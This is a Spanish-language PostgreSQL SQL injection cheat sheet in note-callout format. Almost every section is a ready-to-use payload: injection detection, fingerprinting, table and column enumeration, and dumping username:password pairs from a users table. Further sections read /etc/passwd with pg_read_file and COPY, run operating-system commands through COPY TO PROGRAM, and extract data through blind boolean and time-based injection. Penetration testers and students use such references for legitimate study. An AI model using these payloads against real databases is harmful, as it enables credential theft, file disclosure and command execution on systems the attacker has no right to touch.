.
> [!tip]- 🔍 Detección | `Confirmar si el parámetro es vulnerable a inyección SQL`
> ```sql
> '                                                /* Comillas simples */
> '; SELECT pg_sleep(5)-- -                        /* Sleep (time-based) */
> ' OR 1=1-- -                                     /* OR verdadero */
> ' AND 1=CAST((SELECT version()) AS int)-- -      /* Error provocado */
> ```

> [!tip]- ℹ️ Versión y Motor | `Obtener versión, usuario y base de datos actual`
> ```sql
> ' UNION SELECT NULL,version(),NULL-- -            /* Versión de PostgreSQL */
> ' UNION SELECT NULL,current_user,NULL-- -         /* Usuario actual de la BD */
> ' UNION SELECT NULL,current_database(),NULL-- -   /* Base de datos actual */
> ```

> [!tip]- 📦 Enumeración de Tablas | `Listar tablas del esquema público y no sistémicas`
> ```sql
> ' UNION SELECT NULL,string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -  /* Tablas del schema public */
> ' UNION SELECT NULL,string_agg(table_schema||'.'||table_name,','),NULL FROM information_schema.tables WHERE table_schema NOT IN ('pg_catalog','information_schema')-- -  /* Todas las tablas no sistémicas */
> ```

> [!tip]- 📋 Enumeración de Columnas | `Obtener columnas de una tabla específica`
> ```sql
> ' UNION SELECT NULL,string_agg(column_name,','),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -  /* Columnas de TABLE_NAME */
> ```

> [!tip]- 💾 Extracción de Datos | `Extraer datos de las tablas objetivo`
> ```sql
> ' UNION SELECT NULL,string_agg(username||':'||password,','),NULL FROM users-- -  /* Datos separados por dos puntos */
> ' UNION SELECT NULL,string_agg(username||chr(58)||password,chr(10)),NULL FROM users-- -  /* Con chr() como separador */
> ```

> [!tip]- 📄 Lectura de Archivos | `Leer archivos del sistema operativo`
> ```sql
> ' UNION SELECT NULL,pg_read_file('/etc/passwd'),NULL-- -  /* pg_read_file */
> '; CREATE TABLE tmp(data text); COPY tmp FROM '/etc/passwd'; SELECT * FROM tmp;-- -  /* COPY */
> ```

> [!tip]- ⚡ Ejecución de Comandos | `Ejecutar comandos en el sistema operativo`
> ```sql
> '; COPY (SELECT '') TO PROGRAM 'id > /tmp/output';-- -  /* COPY TO PROGRAM */
> '; CREATE TABLE cmd_out(output text); COPY cmd_out FROM '/tmp/output'; SELECT * FROM cmd_out;-- -  /* Leer resultado */
> ```

> [!tip]- 🦯 Blind SQLi | `Técnicas booleanas y time-based sin respuesta visible`
> ```sql
> ' AND (SELECT SUBSTRING(version(),1,1))='P'-- -  /* Boolean - comparación de caracter */
> ' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -  /* Time-based condicional */
> ' AND (SELECT CASE WHEN (SUBSTRING(current_database(),1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -  /* Extraer carácter con time-based */
> ```

